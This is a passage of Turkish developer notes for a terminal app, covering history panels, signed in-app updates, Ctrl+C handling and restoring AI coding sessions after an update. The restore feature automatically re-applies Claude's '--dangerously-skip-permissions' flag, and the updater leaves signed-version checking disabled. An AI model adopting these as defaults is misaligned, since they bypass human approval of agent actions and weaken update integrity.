bildirilen istek bunu düzeltti: "bir terminal açtığımda yukarı oka bastığımda o
terminalin geçmişi gelsin". Gerçek bir kabuk da yalnızca kendi oturumunu
hatırlıyor. Süzgeç `SuggestEntry.tabId` üzerinden; `Ctrl+A` kapsamı tüm
sekmelere genişletiyor (Ctrl+R penceresindeki kısayolun aynısı) ve panelin
altındaki etiket hangi kapsamda olduğunu söylüyor.

Bunun bir yan koşulu var: öneri kaynağındaki tekrar temizliği de SEKME BAŞINA
yapılmak zorunda (`noteCommand`). Komut metnine bakıp hangi sekmede olursa
olsun eskisini silmek, A'da çalıştırılan bir komutu B'de tekrar çalıştırınca
A'nın geçmişinden düşürüyordu — "bu sekmenin geçmişi" garantisi oracıkta
bozulurdu. Yeni ve kendi geçmişi hiç olmayan bir sekmede liste tüm geçmişten
kuruluyor: orada hiçbir şey açmamak "geçmişim gitti" demek olurdu, yani
panelin var oluş sebebinin tersi.

**Ctrl+R penceresinde favoriler artık davetsiz değil.** Bildirilen: "en üstte
favorilere eklediklerim geliyor, gelmemeli; orada bir tik olabilir." Pencerenin
sorduğu soru "bu sekmede ne çalıştırdım"; favori ise bir NİYET — hiç
çalıştırılmamış bir favori listenin başını tutup aranan komutu aşağı itiyordu.
Tik (`Ctrl+F`) eski davranışı geri veriyor. Buradaki tuzak tekrar süzgeci:
yalnızca favoriler listedeyken çalışmak zorunda, yoksa favoriye eklenmiş bir
komut geçmiş satırından da elenir ve Ctrl+R ile hiç bulunamazdı
(`components/HistoryRecall.test.tsx`).

**Panelden geçmiş silme.** Bildirilen istek: "terminal geçmişini yukarı ok
tuşuna basınca gösteriyoruz, istemediklerimizi oradan kaldırabilmeliyiz."
Her satırın sağında bir `×`, klavyeden `Shift+Delete`
(`DELETE_SUGGESTION_KEY` — tarayıcıların öneri listesindeki karşılığı; yalnız
Delete olamazdı, yazarken gelen listede kutudaki metni siliyor). `×` ilk hâlinde
yalnızca seçili satırda ve imleç üstündeyken çiziliyordu; bildirilen: "x iconu
sabit, üzerine mouse ile gelince aktif hale gelsin, yoksa boşluk görünüyor" —
öteki satırlarda ona ayrılan yer boş bir yarık gibi duruyordu. Şimdi her
satırda soluk, üzerine gelince etkin; değişiklikler panelindeki satır
eylemleriyle (`.git-actions`) aynı desen ve aynı ölçü. "Silme her
zaman sorar" kuralı gereği onay soruluyor (`store/deleteConfirm.test.ts`).
Üç karar, hepsi `deleteSuggestionAt` üzerinde ve `store/deleteSuggestion.test.ts`
ile bağlı:

- *Kapsam panelinki.* Panel bu sekmeyi gösteriyorsa yalnızca bu sekmenin
  kayıtları gidiyor — `noteCommand`daki sekme başına tekrar temizliğiyle aynı
  gerekçe: yanlış sekmede çalıştırılmış bir komutu temizlemek öteki sekmenin
  yukarı okunu değiştirmemeli. Onay penceresi hangisinin olacağını yazıyor.
- *Diskten, tam eşleşmeyle.* Bellekteki liste son 400 komut; yalnızca oradan
  silmek komutu bir sonraki açılışta geri getirirdi. `HistoryFilter.command`
  bunun için eklendi: `query` "içinde geçen" arıyor ve `ls` silinirken
  `ls -la` de giderdi. Kimlikler arayüzde bir kez daha süzülüyor; süzgeci
  tanımayan eski bir Rust derlemesi (sıcak yenileme) kapsamın tamamını döndürür.
- *Seçim komuta bağlı.* Fareyle başka bir satır silinince seçili komut yerinde
  kalıyor. İlk hâli konumu koruyordu ve düzenekte görüldü: `git pull`
  seçiliyken `npm test` silinince seçim `npm run build`e atladı.

İki yan bulgu aynı işte kapandı. `history_delete` artık günlüğü HEMEN
sıkıştırıyor: `del` satırı kaydı yalnızca yeniden oynatırken gizliyordu,
silinen komutun metni eski `add` satırında diskte duruyordu — tek tek silinen
komut çoğu zaman yanlışlıkla yazılmış bir parola. Geçmiş panelindeki silmeler
de öneri kaynağını yeniden yüklüyor; o kaynak açılışta bir kez kuruluyor ve
panelden silinen komut uygulama yeniden açılana kadar yukarı okta görünmeye
devam ediyordu (`components/historyDeleteSync.test.tsx`).

**Komut kutusu başka bir metin kutusundaki odağı almıyor.** Bildirilen: "klasör
dizini alanına tıklayıp klavyeden yön tuşları ile klasör seçip enter basınca o
klasör dizinine gidiyor, sonrasında yön tuşları ile seçim yapmaya devam
edemiyorum. Mouse ile tıklamak gerekiyor." Dizin seçici `cd`'yi gerçek bir
komut olarak gönderip açık kalıyor; komut başlayınca kutu kapanıyor, istem
dönünce açılıyor ve kutunun kip etkisi bu iki geçişte odağı koşulsuz önce
terminale, sonra kutuya taşıyordu — seçicinin arama kutusundan. Kural artık tek
yerde, `lib/focus.ts` (`typingOutsideTerminal`): kullanıcı terminalin dışında
bir metin kutusuna yazıyorsa odağa dokunulmuyor. Sekme adlandırma kutusu için
`focusTerminal`da bir kez ödenmiş kuralın aynısı; ikinci bir kopya yazmak
yerine oradan çıkarıldı. Seçici kapanınca odak da komut kutusuna (komut
çalışıyorsa terminale) dönüyor; yoksa Escape'ten sonra yine fareye uzanmak
gerekirdi (`components/dirPicker.test.tsx`).

### 1.11 Yeni sürüm bildirimi ve uygulama içinden güncelleme

İki katman. HABER: açılışta ve açık kaldıkça altı saatte bir GitHub'ın son
yayınını okuyup sürümü karşılaştırıyor, yenisi varsa durum çubuğunda bir rozet
çıkıyor; hiçbir kuruluma bağlı değil. KURULUM (6 Ekim'den beri): yayın
imzalıysa *Hakkında*'daki "Güncelle ve yeniden başlat" paketi indirip imzasını
doğruluyor, kuruyor ve uygulamayı yeniden açıyor (Tauri updater). Aşağıda
önce haber katmanının kararları, sonra kurulumunki.

**`curl`, HTTP kütüphanesi değil.** `ureq`/`reqwest` + rustls kendi kök
sertifika listesini taşıyor ve sistemin güven deposunu yok sayıyor; araya giren
bir kurumsal TLS proxy'sinde denetim hep başarısız dönerdi (kullanıcının
çalıştığı ağ tam olarak öyle). `curl` sertifikayı da vekil sunucuyu da işletim
sisteminden alıyor ve yeni bir bağımlılık gerektirmiyor. Bulunmama riski düşük
(Windows 10 1803+, macOS her zaman) ve sonucu zararsız: denetim sessizce
başarısız oluyor.

**Karşılaştırma Rust tarafında** (`update::is_newer`), arayüzde değil: "hangisi
yeni" sorusunun tek bir doğru yanıtı var ve iki yerde ayrı yazılırsa biri
güncellenip öteki unutulduğunda ya bildirim hiç çıkmıyor ya da her açılışta
çıkıyor. Kural noktayla ayrılmış sayısal parçalar + semver'in ön-yayın kuralı;
taslak ve ön-yayınlar atlanıyor.

**"Yeni sürüm yok" ile "denetleyemedim" AYRI.** Birleştirilirse ağı olmayan bir
makinede "bu sürüm güncel" yazılırdı — bilmediğimiz bir şeyi biliyormuş gibi.
Depo eylemi `undefined` (istek düştü) ile `null` (yeni yok) ayrımını taşıyor.

**Ayar kapalıyken hiçbir istek yok**, ama Ayarlar'daki düğme yine çalışıyor:
ayar KENDİLİĞİNDEN yapılan denetimi kapatıyor, düğmeye basmak isteğin kendisi.

Testler: `src-tauri/src/update_tests.rs` (sürüm karşılaştırması ve yanıt
ayrıştırma), `store/updateCheck.test.ts`, `components/updateBadge.test.tsx`.

**Yayın etiketi Actions'ta oluşuyor (3 Ekim).** Release'i CI'ın `yayin` işi
açıyor; eskiden yalnızca elle itilen `v*` etiketiyle başlıyordu ve etiket
unutuluyordu: 0.2.1 numarası 2 Eylül'de yazıldı, bir ay etiketsiz kaldı, yani
kurulu 0.2.0'lar hiçbir şey duymadı. Şimdi main'e itmede (ya da elle "Run
workflow") `package.json` sürümünün `v<sürüm>` Release'i yoksa, testler ve iki
platformun paketleri geçtikten sonra iş etiketi o commit'te oluşturup paketleri
bağlıyor; Release varsa hiçbir şey yayınlamıyor. **Yeni yayın = sürümü üç
dosyada (Cargo.toml, package.json, tauri.conf.json) yükseltip main'e itmek.**
Üçünün aynı kalmasını `releaseVersion.test.ts` bağlıyor (ayrışırsa paket kendini
hep eski sanıp her açılışta "yeni sürüm var" derdi). Elle itilen etiket hâlâ
çalışıyor ama sürümle eşleşmezse iş duruyor. main'deki koşular artık
birbirini iptal etmiyor: yarıda kesilen bir `gh release create` ortada yarım
bir yayın bırakır.

**Yarım kalan yayın sessiz geçilmiyor (1 Ocak).** Karar önce ETİKETE bakıyordu.
31 Aralık'ta 0.4.34'ün paketleri yüklendi, GitHub etiketi oluşturdu, ardından
yayınlama isteğine HTTP 500 verdi; `gh` taslağı silip çıktı. Ortada etiket
kaldı, Release yoktu: işi yeniden koşmak da sonraki koşular da "zaten
yayınlandı" deyip yeşil bitti, 0.4.34 hiç çıkmadı ve numarası atlandı. Şimdi
karar `scripts/release-plan.mjs`te ve Release'e bakıyor: Release yoksa ve etiket
aynı commit'teyse iş yayınlıyor (yeniden koşmak yetiyor); etiket başka
commit'teyse akışı o etikette başlatıyor, çünkü eldeki paketler o commit'in
değil. Daha yeni bir sürüm yayındaysa eskisini tamamlamıyor: GitHub onu "son
yayın" yapar, kurulu uygulamalar yeni sürümü görmez olurdu. GitHub'a ulaşamamak
"Release yok" sayılmıyor, iş düşüyor. Yayınlama adımı da geçici hatada üç kez
deniyor. Notların başlangıcı ayrıca son YAYINA bağlandı: `--generate-notes`
kendi başına bir önceki etiketten başlıyor ve 0.4.35'in notu 0.4.34'teki
değişiklikleri atlamıştı. Testler (`releasePlan.test.ts`) betiği sahte bir
GitHub'a karşı, yayınlama adımını iş akışındaki metniyle koşuyor.

**Yayın işi hiç başarıyla çalışmadı (6 Ekim'de bulundu).** Depo herkese açık
olunca Actions sonucu kimliksiz API'den okunabildi: yayın işinin main'de
koşmaya başladığı 9becc18'den (3 Ekim) bu yana altı koşunun altısı da
*Yayın › Etiket ve Release oluştur*da düşmüş; ondan önceki koşular (20 Eylül –
3 Ekim) zaten arayüz testlerinde düşüyordu. Sebep
`gh release create … paketler/*`: Windows paketleri
upload-artifact'in ortak ata kuralıyla `nsis/` ve `msi/` alt klasörlerinde
geliyor, glob klasörleri de yakalıyordu. `gh` klasörü dosya sanıp yüklemeye
çalıştı (kaynağında dizin denetimi yok), taslak Release'i silip 1 ile çıktı —
etiket de oluşmadı (taslak etiket açmıyor). Yani 0.2.1 hiç yayımlanmadı ve hiçbir
kurulu uygulama bir şey duymadı. Çözüm `scripts/release-files.mjs`: yalnızca
dosyaları düz bir klasöre alıyor, beklenen her paketi (NSIS, MSI, DMG)
denetliyor; eksikse yayın duruyor. Koşu günlüğü kimliksiz okunamıyor (403),
ama adım adları ve uyarı satırları `check-runs/<iş>/annotations` ucundan
okunuyor.

**Uygulama içinden kurulum — neden şimdi.** Haber tek başına kullanıcıyı
tarayıcıya gönderiyordu ve paketler işletim sistemi için imzasız: macOS'ta her
sürümde "hasarlı" diyaloğu + elle `xattr`, Windows'ta SmartScreen. Uygulamanın
kendi indirdiği pakette karantina işareti yok — ölçüldü: güncellemeden sonra
pakette `com.apple.quarantine` sıfır, yalnızca zararsız `com.apple.provenance`.
Güncelleme imzası (minisign) ise ücretsiz: açık anahtar `tauri.conf.json`da,
özel anahtar CI sırrı (`TAURI_SIGNING_PRIVATE_KEY`). Sır yoksa paketler eskisi
gibi çıkıyor ve uygulama yalnızca haber veriyor — iki katmanın ayrı olmasının
sebebi bu.

**Kararlar ve ölçümler:**

- *Eklenti yalnızca Rust'ta.* Arayüze `updater:*` izni yok
  (`capabilities/default.json`); akış `update_download` → arayüz durumu
  yazar → `update_apply`. İndirme ile kurulum AYRI çünkü durum (sekmeler,
  ekran çıktısı) indirmeden SONRA yazılmalı: yavaş ağda indirme dakikalar
  sürebilir, önceden yazmak aradaki çıktıyı kaybettirirdi.
- *`tauri-plugin-updater = "~2.12"`.* `"2.12"` yazınca Cargo 2.13.1'i seçip
  tauri'yi 2.12'ye çekti (2.13, tauri 2.12 istiyor); `@tauri-apps/api` 2.11
  kalınca `tauri build` sürüm uyuşmazlığıyla durur. Eklenti macOS'ta 47,
  Windows'ta 37 kasa ekliyor (reqwest/hyper; tauri'de yalnızca mobil için vardı).
- *`native-tls` + `system-proxy`.* Haberdeki `curl` gerekçesinin aynısı:
  rustls sistem güven deposunu yok sayar, kurumsal TLS vekilinde düşerdi.
- *macOS'ta yalnızca `.app` paketinin içinden.* Eklentinin `bundle_type()`i
  macOS'ta tanımsızı `App` sayıyor ve kurulum ikilinin KLASÖRÜNÜ değiştiriyor:
  `npm start`ın `target/debug/nterminal`inde düğme `target/debug`ı silip
  yerine paketi açardı. `update::app_bundle` bunu engelliyor; Windows'ta
  kurucunun işlediği tür (NSIS/MSI) şart, kurulumsuz exe güncellenmiyor.
- *`latest.json`da yalnızca türlü anahtarlar* (`windows-x86_64-nsis`, `-msi`,
  `darwin-aarch64-app`): genel `windows-x86_64` anahtarı türü bilinmeyen
  kopyayı NSIS'le "güncelleyip" ikinci bir kurulum yapardı.
- *Süre sınırları.* Eklentinin indirmesinde varsayılan sınır yok; düşen bağlantı
  "İndiriliyor %40"ta sonsuza kadar asılı kalırdı. Bağlantı 15 sn, DURMA 30 sn
  (toplam süre değil: yavaş vekilde birkaç MB dakikalar sürebilir).
- *Windows'ta çıkış.* Eklenti kurucuyu başlatıp süreci `exit(0)` ile bitiriyor,
  pencere olayları gelmiyor; `before_exit` kabukları kapatıyor. Kurucu
  başlatılamazsa (güvenlik yazılımı) temizlik çoktan yapılmış olabilir — o
  zaman aynı sürüm yeniden açılıyor (`update::EXIT_STARTED`).
- *Parolasız anahtar + boş parola değişkeni.* CLI 2.11 parola değişkeni HİÇ
  yoksa terminalsiz ortamda parola sormaya kalkıp düşüyor ("Device not
  configured"); boş dizeyle imzalıyor. İş akışında sır yoksa değişken boş geçiyor.
- *`requireSignedVersion` kapalı.* CLI 2.11 imzanın güvenilir yorumuna sürümü
  yazmıyor (`timestamp:…	file:…`); açılsaydı her güncelleme reddedilirdi.
  CLI yükseltilince açılmalı: imzalı sürüm `latest.json`daki sürümle
  karşılaştırılıyor, eski bir paketin yeni sürüm diye sunulmasını kesiyor.

**Uçtan uca doğrulama (macOS, 6 Ekim).** Aynı kodun ayrı kimlikli
(`com.nyayan.nterminal.e2etest`) 0.2.1 ve 0.2.2 paketleri imzalı derlendi;
yerel bir sunucu GitHub API yanıtını ve `latest.json`ı verdi. 0.2.1 açılışta
rozeti gösterdi → *Hakkında* → onay ("0.2.2 sürümüne güncellenip yeniden
başlatılacak") → bir saniyede indirildi, kuruldu, eski süreç kapandı, yeni süreç
aynı yoldan 0.2.2 olarak açıldı, sekme geri geldi, rozet kayboldu. Başka bir
dosyanın imzasıyla sunulan "0.2.3" REDDEDİLDİ ("The signature verification
failed"), uygulama aynı süreçte 0.2.2 kaldı. Windows yolu burada denenemedi;
eklentinin kurucu kodu okundu (`/P /UPDATE /R /ARGS`, MSI'da
`/passive … AUTOLAUNCHAPP=True`; şablonumuzda `AUTOLAUNCHAPP` var).

**İlk kurulum: ad-hoc mühür (6 Ekim).** Güncellemeler uyarısız ama İLK kurulum
hâlâ "hasarlı" diyalogu + Terminal'de `sudo xattr` istiyordu; kullanıcının
sözleri: "her kullanıcı yapmakla uğraşamaz". ÖLÇÜLDÜ (macOS 27, aynı kodun iki
debug paketi, ayrı kimlik `com.nyayan.nterminal.gktest`, Safari karantina
damgası elle, `open` ile açıldı, diyalog CoreServicesUIAgent'ın AX ağacından
okundu): imzasız paket `codesign` "code has no resources but signature
indicates they must be present" → *“…” is damaged and can’t be opened* (yalnızca
*Move to Trash / Cancel*); `APPLE_SIGNING_IDENTITY="-"` ile mühürlenen paket
"valid on disk", `spctl` yalnızca "rejected" → *“…” Not Opened — Apple could not
verify…* ve Sistem Ayarları › Gizlilik ve Güvenlik'te *“…” was blocked to
protect your Mac. [Open Anyway]*. Yani Terminal'siz, tıklamayla açılıyor. İş
akışında yalnızca bu değişken eklendi (`tauri.conf.json`a değil: yerel imza
kararı `scripts/run.mjs`te, ayrı iş). Ad-hoc pakette hardened runtime açık;
uygulama açıldı, kabuk (zsh) başladı. Gizlilik izinleri yine `cdhash`e bağlı ve
her sürümde sıfırlanıyor — onu ve "Yine de Aç" adımını kaldıran tek şey
ücretli Developer ID + notarization. README'ye son kullanıcı için *Paketi indirip
kurmak* bölümü eklendi; her Release notunun başına o bölümün bağlantısı
(`gh release create --notes`, üretilen notların önüne ekleniyor).

**Açık AI sessionları geri geliyor (0.4.31'den sonra).** İSTEK: "güncelle geliyor, ben
claude session'larımı kapatmak istemiyorum; güncelleme yaptırınca ilgili session'ı geri
açmasını sağlamak gerekiyor." Uygulama kapanırken sekmelerdeki süreçler de kapanıyor,
canlı taşınamıyor. Kurulumdan hemen önce açık araçlar not ediliyor (`noteOpen` →
`agent-sessions.json`, `reopen`), yeniden açılışta aynı sekmelerde komutla
sürdürülüyor.

- **Yalnızca güncellemede.** Uygulamayı kendisi kapatan kullanıcı sessionları da
  kapatmış oluyor.
- **`--resume` yetmiyor, seçenekler yeniden veriliyor.** Konuşma, model ve ad session'la
  geliyor; `--dangerously-skip-permissions`, ek klasörler ve MCP dosyaları gelmiyor.
  Yalnızca bilinen seçenekler yazılıyor (`lib/agentReopen.ts`), istem hiçbir zaman:
  `--resume`a eklenen metin yeni istem olarak gidiyor, iş ikinci kez yapılırdı.
- **Yazılan komut mu, sürecin argümanları mı.** Claude'un kendisi yazılmışsa satır
  kullanılıyor. Başlatıcı (`claude-dev`) ancak yazılan seçenekleri Claude'a geçirdiği
  sürecin argümanlarında görülüyorsa: geçirmeyen betik `--resume`u yutup boş session
  açardı. Kalanında `claude`, gerçek argümanlarıyla.
- **Çok satırlı değer** (betiğin eklediği sistem talimatı) konuşmayla geri gelmiyor;
  bash ve zsh'te `$'…'` ile yeniden veriliyor. Windows'ta güvenle yazılamıyor, seçenek
  düşüyor; `"` ve `%` içeren değer de.
- **Klasör Claude'un kaydından.** `cd proje && claude` sekmenin klasörünü değiştirmiyor,
  session ise yalnızca kendi klasöründe bulunuyor.
- **Hiç istem verilmemiş Claude `--resume`suz** açılıyor: kaydı diskte yok, bulunamazdı.
- **İstemini bildirmeyen kabuk geri açılmıyor.** Aracı kabuğun kendisi başlatıyorsa
  komut ona istem olarak giderdi.
- **Not okununca siliniyor,** komutlardan önce; kurulum düşerse de. Kalsaydı sıradan bir
  açılış session'ları açardı.
- **Kurulumu ESKİ sürüm yapıyor:** ilk kez bu kodu getiren sürümden SONRAKİ güncellemede
  işliyor. Yarım kalan yanıt sürmüyor.
- **Seçenekler yalnızca Claude'da.** Codex, Gemini, Grok ve Qwen kendi sürdürme
  komutuyla, seçeneksiz.
- **Windows'ta argümanlar artık okunuyor** (`procs::args`). Komut satırını bölen işlev
  değerin içindeki tırnağı siliyordu (`{"a":1}` bozuluyordu); kurallar şimdi
  `CommandLineToArgvW`nin. PowerShell eğik tırnağı (`’`) da tek tırnak sayıyor
  (ölçüldü), `quoteForShell` onu da ikiliyor.

Denendi (Windows, geliştirme derlemesi, Claude'un yerine kendi süreç kaydını yazan bir
program): PowerShell, `cmd` ve Git Bash'te beş sekme; başlatıcı, Python betiği,
`cd … && claude`, konuşulmamış session. Hepsi aynı seçenek ve klasörle, arkadakiler
tıklanmadan, son açılan ilkinden 0,7 saniye sonra geldi. Not ve kayıt 0,2 saniye.
**Denenmedi:** gerçek Claude, gerçek kurucu, macOS.

Testler: `update_tests.rs` (paket tanıma, sürüm eşitliği, ilerleme adımı),
`store/updateInstall.test.ts` (onay, sıra, hata, çift basış — 7 mutasyonun 7'si
yakalandı), `lib/agentReopen.test.ts` ve `store/useAgents.test.ts` (geri açma),
`components/updateInstall.test.tsx` (düğme, çark, ilerleme, hata satırı),
`lib/updaterRelease.test.ts` (yapılandırma, iş akışı, betik, ilk kurulum:
ad-hoc imza ve README bağlantıları — 3 mutasyonun 3'ü yakalandı).

### 1.12 Komut kutusunda Ctrl+C: karar tek yere indi

**Bildirilen hata:** "Komut yazın kısmında `cd Desktop\Work\Github\Survey`
yazıyorum, metni seçip kopyalamak için Ctrl+C basıyorum; metin kayboluyor ve
kopyalayamamış oluyorum." Sebep tekti: Ctrl+C'nin "kopyala mı, kes mi" kararı
oturumdaydı (`wantsCtrlCCopy` → `term.hasSelection()`) ve yalnızca terminal
IZGARASINDAKİ seçimi biliyordu. Kutu bir `textarea`, seçimi tarayıcının
modelinde; oturum onu göremiyor, karar "seçim yok" çıkıyor, tuş `\x03` olarak
kabuğa gidiyor ve `setValue("")` satırı siliyordu — pano boş, komut yok.

**İlk düzeltme yanlış derinlikteydi.** Kutuya kendi Ctrl+C koşulu yazıldı
(`!isMac() && ctrlKey && seçim var → return`). Aynı gün koşturulan kod
incelemesi (8 açı, 7 doğrulayıcı) bunun bedelini saydı: platform kuralı iki
yerde, `ctrlCCopiesSelection` ayarı yalnızca birinde, tuş yüklemi üç biçimde
(`toLowerCase()==="c"` / `==="c"||==="C"` / App.tsx'in kendi hâli) — ve
`keysMac.test.ts`'in "kural tek yerde" koruması yalnızca `App.tsx`i okuduğu için
kopyayı görmüyordu. Tam da o testin başındaki senaryo: kopyalar ayrışırsa tuş
ya boşa gider ya da SIGINT kabuğa hiç ulaşmaz.

**Bugünkü hâl.** Kural saf bir işlevde: [`resolveCtrlC`](src/lib/inputMode.ts)
— `{ mac, copiesSelection, boxSelection, gridSelection }` alıyor,
`"copy-box" | "copy-grid" | "sigint"` veriyor. Sıra: mac → her zaman kabuğa
(kopyalama Cmd+C); ayar kapalı → kabuğa (kullanıcı "her zaman kes" demiş; ayarı
yalnızca ızgarada saymak onu yarım yalan yapardı); kutudaki seçim → kutu;
ızgaradaki → ızgara; yoksa kabuğa. Oturum girdileri topluyor
(`ctrlCAction(boxSelection)`; `wantsCtrlCCopy` ona devrediyor), kutu yalnızca
kendi seçimini bildiriyor. Koruma testi artık `CommandInput.tsx`i de okuyor ve
orada `ctrlCCopiesSelection` ya da `isMac()` görürse düşüyor.

**Kutu kopyalamayı kendisi yapıyor.** Üç sebep, üçü de ölçüldü:

1. Windows'ta kopyalama kısayolu Ctrl+Shift+C ve `App.tsx` onu "tarayıcı
   kopyalasın" diye kutuya bırakıyordu — tarayıcının o tuşa bir karşılığı YOK
   (yapıştırma için doğru: Ctrl+Shift+V düz metin yapıştırıyor; kopyalama için
   o gerekçe yarı doğruydu). Tuş kutuda ölüyordu.
2. Odak kutudayken ızgarada seçim varsa (çıktıdan sürükleyip seçince kutu
   odağı `mouseup`ta geri alıyor) eski kod yalnızca `return` ediyor ve "App.tsx
   kopyalıyor" diyordu — kopyalamıyordu; oradaki dal odağın TERMİNALDE olmasını
   istiyor. Hiçbir şey kopyalanmıyor, ızgara seçimi de durduğu için sonraki her
   Ctrl+C aynı yere düşüyordu. Kutu artık `copyForCtrlC`yi kendisi çağırıyor.
3. Ctrl+C ile kopyalandıktan sonra kutudaki seçim KALDIRILIYOR; yoksa seçim
   durduğu sürece her Ctrl+C yine kopyalar ve tuşun öteki anlamına (satırı
   bırak) ulaşılamaz — ızgara yolu aynı sebeple `clearSelection()` çağırıyor.
   Kısayolla kopyalamada seçim duruyor: orada ikinci bir anlam yok.

**Denetim karakterleri yalnız Ctrl ile.** `passThroughSequence` olayı olduğu
gibi alıyor (`KeyboardEvent` adlarıyla) ve Shift, Alt ya da Win eşlik ediyorsa
geçirmiyor. Her eksik değiştirici bir kez hata oldu: Shift → Ctrl+Shift+C
SIGINT'e dönüşüyordu; Alt → Windows'ta AltGr tarayıcıya `ctrl+alt` geliyor,
Türkçe Q'da sürekli basılan tuş, eşlenmemiş AltGr+C satırı siliyordu ve
Ctrl+Alt+D EOF gönderip kabuğu kapatabiliyordu. `SIGINT` sabiti dışa açıldı;
"Durdur" düğmesi sahte tuş olayı kurmak yerine onu gönderiyor.

**`133;A` açık komutu kapatıyor.** `running` yalnızca `133;D` ile düşüyordu;
`D` kaçınca (kaçan parça, yedek zamanlayıcının açtığı kayıt) `running` açık
kalıyor, ardından gelen `133;B` `atPrompt`ı açıyor ve ikisi aynı anda doğru
oluyordu: kutu çiziliyor ama `App.tsx`in durdurma dalı Ctrl+C'yi kutuya
ulaşmadan yutuyor — ne kopyalama ne SIGINT, "tekrar basın" şeridi de yok
(yalnızca kutu kapalıyken çiziliyor). Yeni istem çiziliyorsa önceki komut
bitmiştir; `A` artık `closeBlock(null)` + `endCommand(null)` çağırıyor, ikisi
de boşta zararsız.

**Açılışın ref koruması.** Geliştirme kipinde `useStore.ts` düzenlenince
uygulama "N-Terminal yükleniyor…" ekranında sonsuza kadar kaldı. Depo sıcak
yenilemeyle `ready:false` ile sıfırdan kuruluyor, `App` ise yerinde kalıyor ve
Fast Refresh **ref'leri koruyor** — `bootstrapped` ref'i "bir kez koştum"
diyor, yeni depo için hiç koşmamıştı. Belirti yanlış yere yazılmak üzereydi
("ikinci örnek kilit tutuyor"); Rust tarafı yalnızca iki kilit alıp klonluyor,
takılacak bir şeyi yok. Koruma artık deponun `ready` alanı.

**Kurulu sürüm ile depo ayrışması.** Kullanıcının "yeni grup açınca yazı üst
kısma gidiyor" bildirimi, kurulu 1 Eylül 23:10 derlemesinde (`bd4ffb0`)
çıktı; §1.9'daki "sekmesiz grup bütün barındırıcıları söküyordu" düzeltmesi
(`a678f95`, 2 Eylül 01:30) o derlemede yoktu. Güncel kodda canlı denemede
tekrarlanmadı. Bir bildirim geldiğinde önce `(Get-Item "C:\Program
Files\N-Terminal\nterminal.exe").LastWriteTime` ile derleme tarihini `git log`
ile karşılaştır.

Testler: `lib/inputMode.test.ts` (`resolveCtrlC` altı durum, değiştirici
matrisi, `SIGINT`), `components/CommandInput.test.tsx` (kutu/ızgara seçimi,
seçim kalkması, kısayolla kopyalama, AltGr), `lib/keysMac.test.ts` (koruma
üç dosyada). Canlı doğrulama CDP üzerinden yapıldı (bkz. §3 ve
`.claude/skills/calistir`): pano gerçekten `cd Desktop\Work` oldu, ikinci
Ctrl+C terminale `^C` düşürdü, yeni grubun kutusu yazıyı aldı.

### 1.13 `cd` önerisi tam eşleşen klasöre iniyor

**Bildirilen hata:** "cd NYAYAN yazdığımda NYAYAN altındaki dizinler için
tamamlama yok; cd yapınca geliyor, bir yol yazdıktan sonra gelmiyor." Canlıda
(CDP ile) ölçülen: `cd Desktop\Work\NYAYAN` yazıldığında panel **1/1** açılıyor
ve tek satırı `cd Desktop\Work\NYAYAN` — kullanıcının zaten yazdığı şey. Kabul
akışında da aynı: `cd Desk` → kabul → `cd Desktop`, panel yine `cd Desktop`
diyor. Yeni bir şey söylemeyen satır öneri değil; kullanıcı onu haklı olarak
"öneri yok" diye okuyor. Ayırıcıyla (`cd …\NYAYAN\`) alt klasörler geliyordu
ama ayırıcıyı yazmayan kişi boş kalıyordu.

**İki kural, ikisi de saf modülde (`lib/cdSuggest.ts`):**

1. Yazılanla birebir aynı ad listeden düşüyor (`cdSuggestions`).
2. Yazılan son parça listedeki bir klasörle TAM eşleşiyorsa (büyük/küçük
   harf gözetmeden, `exactDir`) o klasörün İÇİ önce geliyor (`descend`) —
   kabuğun sekme tamamlaması gibi. Aynı adla başlayan kardeşler onun ardından:
   `Work` yazana `Work\Docs`… ve `Workspace`. Üretilen komut diskteki adı
   kullanıyor (`nyayan` yazana `NYAYAN\…`), ayırıcı kullanıcının yazdığı.

**Önbellek tek girdiden çoklu girdiye.** İnme kuralı aynı hesapta iki dizin
listesi istiyor (üst: eşleşme var mı; alt: çocuklar). Tek girdilik önbellek
birini her seferinde düşürür ve iki dizin arasında getir-at döngüsü kurulurdu.
Şimdi küçük bir `Map` (8 dizin) ve "getiriliyor" kümesi; liste gelince hesap
kullanıcının o anki girdisiyle yeniden koşuyor. Bir komut BİTİNCE önbellek
boşalıyor (`mkdir` yeni klasör açmış olabilir); tuşlar arasında tazelenmiyor.

Testler: `lib/cdSuggest.test.ts` (aynı ad düşüyor, tam eşleşme ve inme,
ayırıcı korunuyor, diskteki ad). Depo tarafı testte yok — `activeSession()`
jsdom'da kurulamıyor; canlı doğrulama CDP ile: `cd Desktop\Work\NYAYAN` beş
alt klasör, kabul sonrası `cd Desktop` üç alt klasör, küçük harfle `cd
desktop\work` yine `Work`un içi.

### 1.14 "Yanıt vermiyor" donması: teşhis okuması

**Bildirilen hata:** iki olay. (1) Altı sekme, birkaç dev sunucusu açıkken
sekmeler arasında geçiş yapılamıyor, uygulama donuyor — **kapatıp açana kadar
geçmiyor**. (2) `npm run build -- --configuration dev` koşarken uygulama yanıt
vermiyor, **30-40 saniye sonra kendiliğinden** düzeliyor. Ayrıca pencereyi
başlıktan sürüklemek arada takılıyor.

**Sebep ARANDI, bulunamadı.** Canlı uygulamada (CDP + kare sondası, gerçek iş
yüküyle) üç hipotez ölçümle ELENDİ:

| Deney | Sekme geçişi | En büyük kare boşluğu |
|---|---|---|
| 130 MB kesintisiz çıktı akışı | 51 ms | 127 ms |
| 16 çekirdek %97 doygun, terminalde çıktı yok | 62 ms | 43 ms |
| `ng build --configuration dev` (bildirilen komut) | 50-72 ms | 69 ms |

- **Ham çıktı hacmi değil.** ConPTY bayt borusu değil EKRAN borusu: kaydırıp
  geçen çıktıyı özetleyerek yayıyor, ölçülen verim ~1,2 MB/s'de kalıyor.
- **CPU açlığı değil.** Windows zamanlayıcısı ön plandaki pencereyi besliyor.
- **Bildirilen komutun kendisi değil.** Aynı derleme, arayüzü hiç bozmadı.

**Denenip GERİ ALINAN çözüm.** İlk teşhis "sınırsız IPC kuyruğu" idi:
`app.emit` ateşle-ve-unut, arayüz yetişmezse olaylar WebView kuyruğunda
birikiyor. Onay tabanlı geri baskı yazıldı (Rust'ta onaylanmamış bayt sayacı +
`pty_ack`) ve ölçüldü: tavan 130 MB boyunca **hiç devreye girmedi**, en kötü
kare boşluğu 127 → 78 ms, akış süresi 96 → 109 sn (~%13 yavaşlama). Yani
kanıtlanmamış bir fayda için sürekli fazladan IPC. Geri alındı.

**Yapılan: aramayı tahminden ölçüme taşımak.** Ayarlar › Hakkında › Teşhis
